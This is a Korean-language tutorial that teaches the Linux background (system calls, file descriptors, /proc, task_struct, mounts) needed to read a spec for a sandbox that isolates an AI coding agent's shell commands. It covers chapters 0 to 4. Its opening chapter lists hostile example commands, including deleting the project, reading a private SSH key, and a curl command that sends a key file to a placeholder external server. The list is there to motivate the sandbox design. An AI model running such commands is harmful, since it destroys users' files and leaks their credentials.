# Agent 샌드박스 기초 (축소판): 명세서를 읽기 위한 리눅스 배경지식

이 문서는 `who`, `more`, `ls`, `cp`, `pwd`, `termios`, TUI, `fork`, `exec`까지 아는 사람이 **[Agent 샌드박스 구현 명세서 (축소판)](https://claude.ai/artifact/6XtjEKvgzxZfTjQHdU7VKH)** 를 혼자 읽을 수 있게 만드는 문서임. 기존 가이드 `docs/sandbox-basics.md`를 축소 설계에 맞게 고쳐 쓴 판임. 기존 가이드는 기존 명세서를 읽을 때 쓰도록 그대로 둠.

읽는 법은 세 가지임.

- 처음이면 0장부터 순서대로 읽음. 뒤 장은 앞 장에서 설명한 말만 씀.
- 특정 단어만 궁금하면 맨 끝 [용어 사전](#부록-a-용어-사전)에서 장 번호를 찾음.
- 명세서를 읽다 막히면 [15장](#15장-명세서-섹션별-안내와-수업-챕터)에서 그 섹션에 필요한 장과 수업 챕터를 찾음.

표기 약속은 넷임.

- **VM 실제 출력**: 2026-10-31에 팀 VM(Ubuntu 24.04.4, 커널 7.0.0-38, aarch64)에서 실제로 받은 값임. 기존 설계의 프로토타입으로 얻은 값이라는 점에 주의.
- **예시**: 설명을 위해 만든 값임.
- **> [변경]**: 기존 가이드와 내용이 달라진 곳임. "기존: … → 지금: …" 형식으로 적음.
- **> [보완]**: 축소안(`docs/sbx-scope-reduction.md`)에 없다가 이번에 더한 내용임.
- **`spike.c`**: 1~8장에 나오는 `spike.c`는 기존 설계로 만든 프로토타입임. 그 장에서 인용하는 부분(파일 쓰기, `dup2`, bind 두 번, cgroup 정리)은 축소판에서도 그대로 씀.

---

## 기존 가이드와 달라진 점

| 기존 장 | 축소판 장 | 바뀐 정도 |
|---|---|---|
| 0~8장 (바닥 지식, namespace, cgroup) | 0~8장 | 거의 그대로. seccomp·pivot_root·overlay·mmap을 언급한 문장만 고침 |
| 9장 pivot_root | 9장 chroot | **새로 씀** |
| 10장 overlayfs | 10장 프로젝트 사본과 순회 비교 | **새로 씀** |
| 11장 seccomp BPF | 11장 seccomp 없이 무엇이 막는가 | **새로 씀** |
| 12장 epoll, timerfd, pidfd | 12장 스레드로 감시하기 | **새로 씀** |
| 13장 데몬, 소켓, 스레드, mmap | 13장 데몬, 소켓, 스레드 | 크게 고침. `SO_PEERCRED`와 `mmap` 삭제, 단일 사용자 소켓 추가 |
| 14장 spike.c를 시간순으로 | 14장 실행 하나를 시간순으로 | **새로 씀**. 프로토타입은 기존 설계라서 새 순서로 따라감 |
| 15장 명세서 섹션별 안내 | 15장 섹션별 안내와 수업 챕터 | 수업 ch 폴더 대응표 추가 |
| 부록 A, B | 부록 A, B | 용어와 실습을 새 설계에 맞춤 |

---

## 전체 지도

```text
0장   뭘 만드는가
────────────── 바닥 지식 ──────────────
1장   커널과 시스템 콜        프로세스는 세상을 커널에게 물어봄
2장   파일의 정체             /proc, /sys는 왜 "파일"인가
3장   프로세스 내부           task_struct, PID 1, 좀비, 스레드
4장   디스크와 mount          블록, ext4, 마운트 표, bind, tmpfs
5장   권한                    uid, capability, setuid
6장   메모리                  가상 메모리, 스왑, OOM
────────────── 샌드박스 부품 ──────────
7장   clone과 namespace       무엇이 보이는가
8장   cgroup v2               얼마나 쓸 수 있는가 (memory.max)
9장   chroot                  어떤 파일이 존재하는가            [변경]
10장  프로젝트 사본           파일 변경을 어떻게 가두는가        [변경]
11장  seccomp 없이 막는 것     권한 없는 uid와 커널 규칙          [변경]
12장  스레드로 감시하기        read, waitpid, 관리 스레드         [변경]
13장  데몬, 소켓, 스레드       sbx 전체 구조                     [변경]
────────────── 합치기 ────────────────
14장  실행 하나를 시간순으로 따라가기                           [변경]
15장  명세서 섹션별 안내와 수업 챕터
```

---

## 0장. 뭘 만드는가

### 문제

AI 코딩 에이전트는 코드를 고치기 위해 셸 명령을 실행함. 대부분은 `gcc`, `pytest`, `git` 같은 평범한 명령임. 그런데 가끔 아래처럼 위험한 명령도 실행함.

```sh
rm -rf src                     # 프로젝트 삭제
cat ~/.ssh/id_ed25519          # 비밀키 읽기
curl http://외부서버 -d @키파일   # 외부로 유출
while :; do :; done            # 무한 루프
python 메모리_폭주.py            # VM 전체를 멈춤
```

### 순진한 해법과 한계

**"위험한 명령어 목록을 만들어서 `rm`을 막자."** 이 방법은 틀렸음. 파이썬 한 줄(`shutil.rmtree`)로도 똑같이 삭제되고, C 프로그램은 `unlink` 시스템 콜을 직접 부름. 문자열 검사로는 모든 표현을 막을 수 없음.

**"VM을 하나 더 띄우자."** 안전하지만 무거움. 명령 하나마다 운영체제를 부팅할 수는 없음. 팀 VM은 메모리 3.8GiB, 디스크 여유 1.4GB임.

### 핵심 통찰

> **프로세스는 세상을 직접 보지 못하고 커널에게 물어봄. 그러니 커널이 이 프로세스에게만 다른 답을 주게 만들면 됨.**

샌드박스는 VM이 아님. `fork`와 `exec` 사이에 커널 설정을 몇 개 끼워 넣은 평범한 프로세스임. 수업에서 만든 셸은 이런 구조임.

```c
pid = fork();
if (pid == 0) execvp(cmd, argv);
```

샌드박스는 이렇게 됨.

```text
일반 셸:   fork ─────────────────────────────────────────▶ exec

샌드박스:  사본 준비 ─ fork ─ 보이는 범위 제한 ─ 자원 제한
                     ─ 루트 교체(chroot) ─ 권한 내림 ──────▶ exec
```

> **[변경]** 기존: 마지막 단계에 "시스템 콜 제한(seccomp)"이 있었음. → 지금: 빠짐. 대신 실행 전에 "사본 준비"가 생김.

`exec`해도 커널이 프로세스에게 건 설정은 사라지지 않음. 그래서 어떤 프로그램이 실행되어도 이 설정을 벗어나지 못함.

이후 내용은 전부 저 중간 단계를 설명하는 것임. 네 개의 층이 각각 다른 질문을 맡음.

| 층 | 맡는 질문 | 부품 | 장 |
|---|---|---|---|
| 보이는 범위 | 다른 프로세스, 네트워크가 보이는가 | namespace | 7장 |
| 자원 | 메모리, CPU, 프로세스를 얼마나 쓰는가 | cgroup | 8장 |
| 파일 | 어떤 파일이 존재하는가, 원본이 바뀌는가 | `chroot`, 프로젝트 사본 | 9, 10장 |
| 권한 | 누구로 실행되는가, 무엇을 못 하는가 | uid, no_new_privs | 5, 11장 |

> **[변경]** 기존: 다섯 층(호출 층 = seccomp, 11장). 파일 층은 pivot_root와 overlayfs. → 지금: 네 층. 호출 층의 일은 권한 층이 대신함(11장).

### sbx 사용 모습

```sh
sbx run -- rm -rf src     # 프로젝트 사본에서 실행
sbx diff 1                # 바뀐 파일 목록 확인 (D src/main.c ...)
sbx discard 1             # 사본을 버림. 원본은 처음부터 건드려지지 않았음
```

### 관련 프로그램

- **Docker**: 같은 커널 기능(namespace, cgroup, overlayfs, seccomp)으로 컨테이너를 실행함. 팀 후보 주제 mini-docker가 이것의 축소판임.
- **bubblewrap**: 같은 기능으로 프로그램을 격리하는 작은 도구임. Claude Code도 리눅스에서 bubblewrap과 프록시로 명령을 격리함.
- **sbx의 차이**: 이미지가 없고 호스트의 `/usr`를 읽기 전용으로 빌려 씀. 결과물은 컨테이너가 아니라 사람이 검토할 수 있는 변경분임.
- **[변경]** 축소판 sbx는 overlayfs와 seccomp을 쓰지 않음. 그래서 Docker보다 단순하고, 보안 제품이라고 주장하지 않음. 목표는 **에이전트의 실수를 막는 격리**임.

---

## 1장. 커널과 시스템 콜

> 이 장을 읽고 나면 풀리는 말: "커널", "시스템 콜", "EPERM", "시스템 콜 번호"

### 문제

프로그램 하나가 디스크를 직접 건드릴 수 있으면, 버그 하나로 다른 사람 파일까지 망가짐. 메모리를 직접 건드릴 수 있으면 다른 프로세스의 비밀번호도 읽을 수 있음. 누군가 중간에서 통제해야 함.

### 핵심: 커널은 항상 메모리에 있는 관리자 프로그램임

**커널(kernel)** 은 부팅할 때 메모리에 올라와서 꺼질 때까지 있는 프로그램임. 하드웨어를 직접 다룰 수 있는 건 커널뿐임.

CPU에는 동작 모드가 두 개 있음.

| 모드 | 누가 실행되는가 | 할 수 있는 일 |
|---|---|---|
| 유저 모드 | `ls`, `bash`, 네가 짠 프로그램 | 계산, 자기 메모리 읽기/쓰기만 |
| 커널 모드 | 리눅스 커널 | 하드웨어, 모든 메모리 접근 |

유저 모드 프로그램이 디스크 읽기 같은 일을 하고 싶으면 부탁해야 함. 이 부탁이 **시스템 콜(system call, syscall)** 임. `open`, `read`, `write`, `fork`, `execvp`가 다 이것이거나, 이것을 감싼 함수임.

```text
유저 모드     프로그램: read(fd, buf, 100)
                  │  CPU 명령어(aarch64는 svc)로 커널 진입
──────────────────▼──────────────────────────
커널 모드     커널: 권한 검사 → 작업 → 결과 복사
                  │
──────────────────▼──────────────────────────
유저 모드     프로그램: 반환값을 받고 계속 실행
```

비유하면 커널은 은행 창구 직원이고 프로세스는 손님임. 손님은 금고에 못 들어가고 창구로 요청만 함. 다만 이 비유는 여기까지만 맞음. 손님은 창구를 피해 갈 방법이 없음. 메모리 보호를 CPU 하드웨어가 강제하기 때문임.

### 왜 이게 샌드박스의 근거인가

프로세스가 바깥세상을 아는 유일한 통로가 시스템 콜임. 그러니까 시스템 콜의 답을 바꾸면 그 프로세스의 세상이 바뀜.

`who`가 정확히 이렇게 동작했음. VM에서 `strace who`를 찍은 실제 출력임.

```text
openat(AT_FDCWD, "/var/run/utmp", O_RDONLY|O_CLOEXEC) = 3
```

**strace** 는 프로그램이 부르는 시스템 콜을 전부 찍어 주는 도구임. 앞으로 샌드박스 디버깅에서 제일 많이 쓸 도구이니 기억해 둘 것. 명세서의 리스크 표에서 "strace로 추적한다"가 이 도구임.

### 시스템 콜 번호

시스템 콜은 이름이 아니라 번호로 커널에 전달됨. VM의 헤더 파일 실제 내용임.

```c
#define __NR_mount 40
#define __NR_pivot_root 41
#define __NR_openat 56
#define __NR_read 63
#define __NR_write 64
#define __NR_ptrace 117
#define __NR_clone 220
#define __NR_clone3 435
```

번호는 CPU 종류마다 다름. x86_64에서 `read`는 0번이지만 aarch64에서는 63번임. 기존 설계의 seccomp 필터가 CPU 종류부터 확인했던 이유가 이것임. 축소판은 seccomp을 쓰지 않음(11장).

`syscall()` 함수를 쓰면 C 표준 라이브러리(glibc)에 포장 함수가 없어도 번호로 직접 부를 수 있음. 기존 프로토타입 `spike.c`의 `syscall(SYS_pivot_root, ".", ".old")`가 그런 경우였음. 축소판의 `chroot`는 glibc 함수가 있어 그냥 부름. 이 사실은 "`ps` 프로그램을 지우면 되지 않나"가 틀린 이유이기도 함. 프로그램이 없어도 시스템 콜은 직접 부를 수 있음.

### 실패를 알리는 방법: errno

시스템 콜이 실패하면 보통 -1을 반환하고 전역 변수 `errno`에 이유 번호를 남김. 명세서에 나오는 것들임.

| 이름 | 번호 (VM 실제 값) | 뜻 | 어디서 나오는가 |
|---|---|---|---|
| `EPERM` | 1 | 허가되지 않음 | 권한 없는 uid가 `mount`·`chroot`를 부를 때, chroot 안에서 user namespace를 만들 때 **[변경]** |
| `ENOENT` | 2 | 파일이 없음 | `~/.ssh`가 샌드박스에 없을 때 |
| `EAGAIN` | 11 | 지금은 자원이 없음 | `pids.max`에 걸린 `fork` |
| `EACCES` | 13 | 권한 거부 | 다른 사용자가 0600 소켓에 `connect`할 때 **[변경]** |
| `EINVAL` | 22 | 인자가 잘못됨 | 잘못된 마운트 플래그 조합 **[변경]** |
| `ENETUNREACH` | 101 | 네트워크에 도달 못 함 | 샌드박스에서 외부 접속할 때 |

프로토타입 결과의 `[Errno 11] Resource temporarily unavailable`과 `[Errno 101] Network is unreachable`이 바로 이 표의 값임.

### 트레이드오프

시스템 콜은 일반 함수 호출보다 느림. CPU 모드를 바꾸고 인자를 검사해야 하기 때문임. 대신 안전과 공정한 자원 분배를 얻음.

---

## 2장. "파일"의 정체: fd, VFS, /proc, /sys

> 풀리는 말: "fd", "/proc", "/sys/fs/cgroup", "파일에 쓰면 커널 설정이 바뀐다"

### 문제

네가 `who`에서 읽은 `/var/run/utmp`는 진짜 파일 같음. 그런데 명세서에서는 `memory.max`라는 "파일"에 숫자를 쓰면 메모리가 제한된다고 함. 파일에 썼는데 왜 커널 동작이 바뀌는가.

### 오개념부터 고침

**"파일 = 디스크에 저장된 바이트"** 는 틀렸음. 리눅스에서 파일은 **`open`, `read`, `write`를 할 수 있는 대상**임. 뒤에서 무슨 일이 일어나는지는 파일마다 다름.

VM 실제 출력임. 같은 "일반 파일"인데 크기가 0임.

```text
/proc/meminfo                       size=0     regular empty file
/proc/self/status                   size=0     regular empty file
/sys/fs/cgroup/cgroup.controllers   size=0     regular empty file
/run/utmp                           size=2400  regular file
```

크기가 0인데 `cat /proc/meminfo`는 내용을 보여 줌. 실제 추적 결과임.

```text
openat(AT_FDCWD, "/proc/meminfo", O_RDONLY) = 3
read(3, "MemTotal:        3987236 kB\nMemF"..., 131072) = 1588
```

저장된 내용이 없음. `read`하는 순간 **커널이 그 자리에서 글자를 만들어 줌**.

### 동작 원리: VFS

`read`가 커널에 들어오면 커널의 **VFS(Virtual File System, 가상 파일 시스템)** 계층이 받음. VFS는 "이 파일의 주인이 누구냐"를 보고 해당 구현 함수를 호출함.

```text
               read(fd, ...)
                    │
                  [ VFS ]    이 파일의 담당자는 누구인가
        ┌──────────┼───────────┬────────────┐
        ▼          ▼           ▼            ▼
      ext4       tmpfs        proc        cgroup2
   디스크 읽기  메모리 읽기  커널 정보 생성  설정값 처리
```

C로 치면 함수 포인터 표임. 파일 종류마다 `read`, `write` 칸에 다른 함수가 들어 있음. 그래서 `memory.max`에 `write`하면 커널의 메모리 제한 함수(소스상 `memory_max_write`)가 호출되고, 그 함수가 값을 저장함.

즉 파일은 커널과 대화하는 **공통 창구**임. 새 시스템 콜 없이 `open`, `read`, `write`만으로 커널을 설정할 수 있음. `spike.c`의 `wfile()`이 정말로 `open` + `write`가 전부임.

### fd(파일 디스크립터)

`open`이 돌려주는 3 같은 숫자가 **fd(file descriptor)** 임. 프로세스별 "열린 파일 표"의 칸 번호임. 0은 stdin, 1은 stdout, 2는 stderr임.

```text
프로세스의 fd 표          커널의 열린 파일 객체
  0  ─────────────────▶  터미널
  1  ─────────────────▶  터미널
  2  ─────────────────▶  터미널
  3  ─────────────────▶  /var/run/utmp
```

꼭 기억할 성질이 셋 있음.

1. **`fork`하면 fd 표가 복사됨.** 그래서 파이프로 부모와 자식이 대화할 수 있음.
2. **`exec`해도 fd는 유지됨.** 셸의 리다이렉션(`>`)이 이 성질로 동작함.
3. **`O_CLOEXEC`를 붙인 fd는 `exec`할 때 자동으로 닫힘.** 비밀 fd가 샌드박스 안으로 새지 않게 함.

`spike.c`의 `dup2(c->out_w, 1)`은 "1번 칸이 파이프를 가리키게 바꿔라"임. 이후 명령의 출력은 터미널이 아니라 파이프로 감. `close_range(3, ~0U, 0)`은 3번 이상을 전부 닫음. 데몬이 연 파일이 샌드박스로 새는 것을 막음.

### 파이프의 EOF로 신호 보내기

**파이프(pipe)** 는 커널 안의 버퍼이고, 한쪽에서 `write`하면 다른 쪽에서 `read`함. 데이터가 없으면 `read`는 잠듦. 그리고 **쓰는 쪽이 전부 닫히면 `read`는 0을 반환하며 깨어남**. 이것이 EOF임.

프로토타입은 이 성질을 시작 신호로 씀. 자식은 `read`에서 멈춰 있고, 부모는 준비를 마친 뒤 `close`만 함. 8장에서 다시 나옴.

### /proc: 커널이 프로세스 정보를 보여 주는 창구

`/proc`는 디스크에 없고 커널이 만들어 보여 주는 파일 시스템임. **procfs**라고 부름. VM에서 `ls /proc`을 하면 숫자 디렉터리가 나오는데, 각각이 PID임.

```text
/proc/1/            PID 1번 프로세스의 정보
/proc/self/         지금 읽고 있는 나 자신
/proc/self/status   내 상태
/proc/self/fd/      내가 연 fd
/proc/self/ns/      내 namespace (7장)
/proc/self/cgroup   내 cgroup (8장)
/proc/self/mountinfo 내가 보는 마운트 표 (4장)
/proc/meminfo       시스템 메모리 상황
```

`grep`이 자기 자신의 `/proc/self/status`를 읽은 실제 출력임.

```text
Name:   grep
Pid:    23348
PPid:   23336
Uid:    1000  1000  1000  1000
NSpid:  23348
VmSize:    8912 kB
VmRSS:     2116 kB
Threads:   1
CapEff: 0000000000000000
NoNewPrivs: 0
Seccomp:    0
```

여기 나온 항목 대부분이 이 문서의 주제임. 뒤로 가면서 각 줄을 다 읽을 수 있게 됨.

**핵심 사실: `ps`는 `/proc`을 읽는 프로그램임.** `who`가 `utmp`를 읽는 것과 같은 구조임. 실제 추적 결과임.

```text
openat(AT_FDCWD, "/proc", O_RDONLY|O_NONBLOCK|O_CLOEXEC|O_DIRECTORY) = 3
openat(AT_FDCWD, "/proc/23472/status", O_RDONLY) = 3
openat(AT_FDCWD, "/proc/23472/stat", O_RDONLY) = 3
```

`ls`처럼 `/proc` 디렉터리를 읽어 숫자 이름을 찾고, 각각의 파일을 읽어 표로 출력함. 그래서 샌드박스는 PID namespace를 만든 뒤 `/proc`을 새로 마운트해야 함. 그러지 않으면 `ps`가 옛 `/proc`을 읽어 VM 전체 프로세스를 보여 줌. 조립 과정 페이지의 2단계에서 나온 "getpid는 1인데 ps는 전체를 보여 줌"이 이 현상임.

### /sys: 커널 설정 창구

`/sys`도 커널이 보여 주는 가상 파일 시스템(**sysfs**)임. 그 아래 `/sys/fs/cgroup`은 cgroup 전용 가상 파일 시스템(**cgroup2**)임.

| 파일 시스템 | 위치 | 내용 |
|---|---|---|
| procfs | `/proc` | 프로세스 정보, 일부 커널 설정 |
| sysfs | `/sys` | 장치, 커널 객체 |
| cgroup2 | `/sys/fs/cgroup` | 자원 제한 |
| devtmpfs | `/dev` | 장치 파일 |
| tmpfs | `/run`, `/dev/shm` | 메모리에 저장하는 파일 |

### 트레이드오프

"파일로 커널 설정"은 C 코드도 셸(`echo`)도 같은 방식으로 쓸 수 있어 단순함. 대신 형식이 문자열이어서 프로그램마다 직접 파싱해야 함. `spike.c`의 `rkey()`가 `memory.events`의 글자를 파싱하는 함수임.

### 인접 개념

Plan 9 운영체제가 이 "모든 것을 파일로" 생각을 극단까지 밀어붙였음. 네트워크 수업의 소켓도 fd로 다룸(13장).

---

## 3장. 프로세스 내부: task_struct, PID 1, 좀비, 스레드

> 풀리는 말: "PID 1", "고아 프로세스를 거둔다", "좀비", "128 + 시그널 번호", 그리고 `clone`을 이해할 준비

### 커널의 프로세스 장부

커널은 프로세스 하나마다 C 구조체 하나를 들고 있음. 이름은 **`task_struct`** 임. 프로세스의 모든 것이 여기서 시작됨.

```text
task_struct (프로세스 하나)
 ├─ pid               프로세스 번호
 ├─ cred         ──▶  uid, gid, capability      5장
 ├─ mm           ──▶  메모리 지도               6장
 ├─ files        ──▶  fd 표                     2장
 ├─ fs           ──▶  루트 디렉터리, 현재 디렉터리  9장
 ├─ sighand      ──▶  시그널 처리기
 ├─ nsproxy      ──▶  어떤 namespace를 보는가    7장
 ├─ cgroups      ──▶  어떤 cgroup에 속하는가     8장
 └─ seccomp      ──▶  시스템 콜 필터            (축소판은 안 씀)
```

구조를 눈여겨볼 것. **대부분 포인터임.** 프로세스의 성질은 "어떤 표를 가리키느냐"로 결정됨. 샌드박스는 프로세스 코드를 고치는 게 아니라 **이 포인터들이 가리키는 곳을 바꾸는 일**임. 이 그림 하나가 이 문서 전체의 뼈대임.

### fork의 실체

`fork`는 이 구조체를 복사해 자식을 만드는 일임. 각 포인터를 어떻게 처리할지 정하는 스위치가 있는데, 그 스위치가 7장의 `clone` 플래그임.

놀라운 사실 하나. 지금 리눅스에서 `fork`는 대개 `clone` 시스템 콜로 처리됨. VM에서 `sh -c '/bin/true'`를 추적한 실제 출력임.

```text
clone(child_stack=0xfffff6335840, flags=CLONE_VM|CLONE_VFORK|SIGCHLD ...
[pid 23489] execve("/bin/true", ["/bin/true"], ...)
```

프로그램을 만드는 데 `fork` 시스템 콜이 아예 안 보임. 셸이 `clone`을 부르고 있음. `CLONE_VM|CLONE_VFORK`는 "어차피 바로 `exec`할 테니 메모리를 복사하지 말고 공유해라"라는 최적화임.

### exec가 바꾸는 것과 유지하는 것

샌드박스 설계의 근거가 되는 표임.

| exec 때 | 항목 |
|---|---|
| 교체됨 | 코드, 데이터, 힙, 스택 |
| 유지됨 | PID, 부모, uid, namespace, cgroup, 루트·현재 디렉터리, no_new_privs, fd (`O_CLOEXEC` 제외) |
| 초기화됨 | 시그널 처리기 |

"유지됨" 줄이 샌드박스의 핵심임. `exec` 전에 건 제한은 `exec` 뒤의 프로그램이 벗어나지 못함.

### 종료와 wait, 좀비

자식이 끝나도 커널은 종료 코드를 알려 줘야 하므로 `task_struct`를 조금 남겨 둠. 부모가 `wait`로 받아 갈 때까지 남은 상태가 **좀비(zombie)** 임. VM에서 일부러 만든 실제 출력임.

```text
    PID    PPID STAT COMMAND
  23500   23499 Z    python3
```

`Z`가 좀비임. 부모가 `waitpid`를 부르자 사라졌고, 받은 상태 값은 1792였음. 1792는 `7 << 8`임. 종료 코드 7이 비트에 포장된 것임. `WEXITSTATUS`, `WIFSIGNALED` 매크로가 이것을 풀어 줌.

명세서의 종료 이유 판정이 이 값을 씀.

```c
WIFEXITED(st) ? WEXITSTATUS(st) : 128 + WTERMSIG(st);
```

`128 + 시그널 번호`는 셸의 관습임. SIGKILL이 9번이니 137이 됨. VM에서 `sh -c 'kill -9 $$'; echo $?`의 실제 결과도 137임.

### 고아와 PID 1

부모가 자식보다 먼저 죽으면 자식은 **고아(orphan)** 가 됨. 고아는 **PID 1** 프로세스의 자식으로 옮겨짐. PID 1이 `wait`로 고아를 거둠(reap)으로써 좀비가 쌓이는 것을 막음.

```text
PID    PPID USER COMMAND
  1       0 root systemd      ← VM 실제 출력. 부팅 때 맨 처음 뜬 프로세스
```

PID 1은 특별한 점이 셋 있음.

1. 고아를 전부 물려받음.
2. 처리기를 등록하지 않은 시그널은 같은 namespace 안에서 보낸 것이면 무시됨. `kill -9`도 안쪽에서는 소용없음.
3. **PID namespace의 PID 1이 죽으면 커널이 그 namespace의 나머지 프로세스를 전부 SIGKILL로 죽임.**

3번은 샌드박스에서 아주 편리함. 프로토타입의 첫 번째 버그도 여기서 해결됨. PID 1이 "자식이 전부 끝나길" 기다리게 만들었더니, 백그라운드에 남은 `sleep 30` 때문에 실행이 30초를 끌었음. 그래서 **실제 명령만 기다리고 바로 종료**해서 나머지를 커널이 죽이게 고쳤음. 결과가 30010ms에서 24.5ms로 줄었음.

사용자 명령을 PID 1로 바로 실행하지 않는 이유도 위 성질에 있음. 일반 프로그램은 고아를 거둘 줄 모르고 시그널 동작도 달라짐. 그래서 `clone`한 자식은 PID 1로 남고, 한 번 더 `fork`한 손자가 실제 명령을 실행함.

```text
sbxd (바깥)
  └─ 자식: 샌드박스 안 PID 1 (거두기만 함)
       └─ 손자: 실제 명령 (exec)
```

### 스레드도 clone임

리눅스에서 스레드는 "메모리를 공유하는 프로세스"임. 별도 구조가 없고 `task_struct`를 씀. 파이썬 스레드를 만들 때의 실제 추적 결과임.

```text
clone3({flags=CLONE_VM|CLONE_FS|CLONE_FILES|CLONE_SIGHAND|CLONE_THREAD|...
```

`CLONE_VM`은 메모리, `CLONE_FILES`는 fd 표를 공유하라는 뜻임. 포인터를 복사하지 않고 같은 곳을 가리키게 함. 즉 프로세스와 스레드의 차이는 **`clone`의 플래그 차이**임.

```text
              메모리    fd 표    namespace
fork          복사      복사      공유
스레드         공유      공유      공유
샌드박스 clone  복사      복사      새로 만듦
```

이 표를 이해했으면 7장의 절반을 끝낸 것임.

---

## 4장. 디스크와 mount

> 풀리는 말: "블록", "파티션", "ext4", "슈퍼블록", "마운트", "마운트 지점", "마운트 표", "mountinfo", "fstab", "unmount", "bind mount", "remount", "tmpfs", "MS_NOSUID", "마운트 전파", "MS_PRIVATE"

### 문제

디스크는 번호 붙은 블록의 나열일 뿐임. 파일도 디렉터리도 없음. 그런데 우리는 `/home/kangmin/a.txt`라는 트리를 봄. 트리는 누가 만드는가. 그리고 USB를 꽂으면 그것은 트리 어디에 나타나는가.

### 블록과 파티션

디스크는 바이트 하나씩 관리하기에 너무 큼. 그래서 파일 시스템은 일정한 크기로 묶어 다루고, 이 묶음이 **블록(block)** 임. ext4는 보통 4KB를 씀.

```text
블록 번호    0      1      2      3      4     ...
           ┌──────┬──────┬──────┬──────┬──────┐
           │ 4KB  │ 4KB  │ 4KB  │ 4KB  │ 4KB  │ ...
           └──────┴──────┴──────┴──────┴──────┘
```

그래서 1바이트 파일도 데이터 블록을 통째로 하나 차지함. 공간은 조금 낭비되지만 위치를 블록 번호로만 관리하면 되니 구조가 단순해짐.

**파티션(partition)** 은 디스크 하나를 구역으로 나눈 것임. VM의 `/dev/nvme0n1p2`는 "첫 NVMe 디스크의 2번 파티션"이라는 뜻임. 파일 시스템은 보통 파티션 하나에 하나씩 만듦.

디스크를 쓰게 되기까지 단계는 셋임.

```text
1. 파티션 나누기     디스크를 구역으로 나눔
2. mkfs             그 구역에 ext4 형식을 기록함 (포맷)
3. mount            완성된 파일 시스템을 트리에 붙임
```

2번까지는 파일 시스템이 있어도 경로로 접근할 수 없음. 3번을 해야 비로소 경로가 생김.

### 파일 시스템

**파일 시스템(file system)** 은 블록 위에 "파일과 디렉터리"를 구현하는 저장 형식임. **ext4**가 리눅스 기본 형식임.

`ls`를 구현하며 본 내용을 다시 꺼내면 이렇게 됨.

- **슈퍼블록(superblock)**: 파일 시스템 전체의 정보(크기, 블록 크기, 빈 공간 등)임. 마운트할 때 커널이 가장 먼저 읽음.
- **inode**: 파일의 속성(크기, 권한, 데이터 위치)을 담는 구조체임. `stat`이 읽는 것이 이것임.
- **디렉터리**: "이름 → inode 번호" 목록임. `readdir`이 읽는 것이 이것임.
- **데이터 블록**: 파일의 실제 내용임.

inode에는 이름이 없음. 이름은 디렉터리에만 있음.

`pwd`를 구현할 때 `.`과 `..`의 inode가 같은 곳에서 멈췄음. 실제 출력임.

```text
2 /
2 /..
```

### mount: 트리에 붙이기

시스템에는 파일 시스템이 여러 개 있음. 디스크의 ext4, 메모리의 tmpfs, 커널 정보를 보여 주는 proc 등임(2장 VFS). 윈도우는 `C:\`, `D:\`처럼 저장 장치마다 트리를 따로 둠. 리눅스는 트리를 `/` 하나만 두고, 나머지를 그 안에 붙임.

디스크 하나가 트리 전체를 담을 필요는 없음. 파일 시스템 하나를 **기존 트리의 어떤 디렉터리에 붙이는 일**이 **마운트(mount)** 임. 붙은 자리가 **마운트 지점(mount point)** 임.

> **핵심: 마운트는 파일을 옮기지 않음. "이 디렉터리부터는 저 파일 시스템에서 찾아라"라는 연결을 커널의 표에 추가할 뿐임.**

```text
ext4 (/dev/nvme0n1p2)         tmpfs
  /                             (메모리에 있는 파일들)
  ├─ home                         utmp
  ├─ usr                          lock/
  └─ run  ◀───────── 여기에 붙임 ─┘
```

맥에서 USB를 꽂으면 `/Volumes/USB`에 나타나는 것과 같음. 다만 리눅스는 이 동작을 부팅 때부터 항상 쓰고, 프로그램이 직접 호출할 수 있다는 점이 다름.

마운트하면 그 디렉터리의 원래 내용은 **지워지지 않고 가려짐**. 떼면(unmount) 다시 보임.

헷갈리기 쉬운 점이 셋 있음.

- **"tmpfs는 ext4 위에 구현돼 있다"는 틀림.** 그림에서 tmpfs가 ext4 트리에 붙어 있을 뿐, 데이터는 메모리에 있음. 둘은 VFS 아래에 나란히 있는 별개의 구현임(2장). `/run`이라는 빈 디렉터리 자리만 ext4에 있음.
- **tmpfs와 proc은 같은 종류가 아님.** 둘 다 디스크에 없지만 tmpfs는 쓴 내용을 메모리에 실제로 저장함. proc은 저장하지 않고 읽을 때 커널이 내용을 만들어 줌.
- **`/run`은 파일 시스템 이름이 아님.** `/run`은 경로이고 거기 붙은 파일 시스템의 종류가 tmpfs임. 그래서 tmpfs를 다른 경로에 또 붙일 수도 있음. `/dev/shm`도 tmpfs임(2장 표).

**`/proc`, `/run`, `/sys`가 다 마운트임.** VM에서 받은 실제 표임.

```text
TARGET            SOURCE          FSTYPE     PROPAGATION
/                 /dev/nvme0n1p2  ext4       shared
/proc             proc            proc       shared
/sys              sysfs           sysfs      shared
/sys/fs/cgroup    cgroup2         cgroup2    shared
/dev              udev            devtmpfs   shared
/run              tmpfs           tmpfs      shared
```

VM에는 50개가 있음. 커널 메모리에 있는 이 목록이 **마운트 표**임. 경로를 찾을 때 커널이 참고하고, `/proc/self/mountinfo`로 볼 수 있음. 정확히는 표(실제로는 트리 구조)가 프로세스마다 하나씩 있는 게 아니라 프로세스들이 **공유**함. 뒤의 [마운트 표는 누가 가지는가](#마운트-표는-누가-가지는가)에서 설명함.

`stat`의 장치 번호로도 확인됨. `/`와 `/home`은 같은 파일 시스템이고 `/proc`은 다름.

```text
/      inode=2       dev=66306
/home  inode=915713  dev=66306
/proc  inode=1       dev=28
```

### 경로 탐색: 커널이 마운트 지점에서 갈아타는 과정

`open("/run/utmp")`를 호출하면 커널은 경로를 한 칸씩 따라감.

```text
1. 시작 위치: 프로세스의 / (ext4)
2. ext4의 / 디렉터리에서 "run"을 찾음
3. 이 자리가 마운트 지점인지 표에서 확인 → 맞음
4. 위치를 tmpfs의 루트로 바꿈                 ← 갈아탐
5. tmpfs에서 "utmp"를 찾음
6. 찾은 파일을 fd로 돌려줌
```

프로그램은 이 과정을 모름. 그저 `open` 한 번이고, 4번에서 파일 시스템이 바뀌어도 `read`는 VFS가 tmpfs의 구현으로 넘겨 줌.

커널은 현재 위치를 디렉터리만이 아니라 **(마운트, 디렉터리) 쌍**으로 기억함. 뒤에 나오는 bind mount처럼 같은 디렉터리가 여러 경로로 보일 수 있어서, 어느 경로로 들어왔는지까지 알아야 `..`로 돌아갈 곳이 정해지기 때문임.

그래서 마운트 경계의 `..`은 바깥 트리로 올라감. `/proc/..`는 `/`임.

